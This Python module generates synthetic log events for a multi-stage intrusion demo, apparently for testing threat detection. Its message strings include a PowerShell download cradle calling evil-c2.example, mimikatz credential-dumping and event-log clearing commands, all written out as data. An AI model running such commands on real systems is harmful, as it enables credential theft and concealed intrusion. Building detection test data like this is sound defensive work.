"""Realistic multi-stage intrusion demo dataset (synthetic, clearly tagged)."""
from .core import normalize


def demo_events() -> list[dict]:
    raw = []
    # Stage 1: recon + brute force from known-bad IP
    raw.append(("suricata", {"ts": "2026-12-25T02:10:00+00:00", "host": "srv-web-01",
                             "src_ip": "45.155.204.117", "action": "port_scan",
                             "message": "ET SCAN Nmap Scripting Engine"}))
    for i in range(8):
        raw.append(("auth", {"ts": f"2026-12-25T02:{12+i:02d}:00+00:00", "host": "srv-web-01",
                             "user": "admin", "src_ip": "45.155.204.117", "service": "ssh",
                             "action": "auth_failure",
                             "message": "Failed password for admin from 45.155.204.117"}))
    raw.append(("auth", {"ts": "2026-12-25T02:21:00+00:00", "host": "srv-web-01", "user": "admin",
                         "src_ip": "45.155.204.117", "service": "ssh", "action": "auth_success",
                         "message": "Accepted password for admin from 45.155.204.117"}))
    # Stage 2: execution + download cradle + C2
    raw.append(("sysmon", {"ts": "2026-12-25T02:24:00+00:00", "host": "srv-web-01", "user": "admin",
                           "process": "powershell.exe",
                           "message": "powershell -enc aQBmACAAKABpAHcAcgAgAGgAdAB0AHAA DownloadString evil-c2.example"}))
    raw.append(("suricata", {"ts": "2026-12-25T02:26:00+00:00", "host": "srv-web-01", "user": "admin",
                             "dst_ip": "185.220.101.4", "domain": "evil-c2.example",
                             "message": "ET MALWARE Known C2 beacon"}))
    # Stage 3: persistence + discovery
    raw.append(("sysmon", {"ts": "2026-12-25T02:30:00+00:00", "host": "srv-web-01", "user": "admin",
                           "process": "schtasks.exe", "message": "schtasks /create /tn UpdateCheck /tr payload.exe"}))
    raw.append(("sysmon", {"ts": "2026-12-25T02:32:00+00:00", "host": "srv-web-01", "user": "admin",
                           "process": "cmd.exe", "message": "net user /domain && whoami /all"}))
    # Stage 4: credential theft + lateral movement to DC
    raw.append(("sysmon", {"ts": "2026-12-25T02:40:00+00:00", "host": "ws-rahim", "user": "rahim",
                           "process": "mimikatz.exe", "message": "sekurlsa::logonpasswords lsass"}))
    raw.append(("windows", {"ts": "2026-12-25T02:45:00+00:00", "host": "dc-01", "user": "rahim",
                            "src_ip": "192.168.1.50", "action": "smb_admin_share",
                            "message": "ADMIN$ share accessed from ws-rahim"}))
    # Stage 5: exfiltration + honeypot + log clearing
    raw.append(("netflow", {"ts": "2026-12-25T03:05:00+00:00", "host": "srv-file-01", "user": "rahim",
                            "dst_ip": "185.220.101.4", "action": "net_out", "bytes_out": 240_000_000,
                            "message": "240MB outbound to external IP"}))
    raw.append(("honeypot", {"ts": "2026-12-25T03:10:00+00:00", "host": "honeypot-01",
                             "src_ip": "45.155.204.117", "message": "SSH login attempt on decoy"}))
    raw.append(("sysmon", {"ts": "2026-12-25T03:12:00+00:00", "host": "dc-01", "user": "rahim",
                           "process": "wevtutil.exe", "message": "wevtutil cl Security"}))
    # Benign background
    for i, user in enumerate(["rahim", "karim", "fatema"]):
        raw.append(("auth", {"ts": f"2026-12-25T09:0{i}:00+00:00", "host": "ws-rahim", "user": user,
                             "src_ip": "192.168.1.50", "service": "ssh", "action": "auth_success",
                             "message": f"Accepted password for {user}"}))
    events = []
    for i, (source, item) in enumerate(raw):
        item = dict(item, id=f"demo_{i:03d}", synthetic=True)
        events.append(normalize(source, item))
    return events
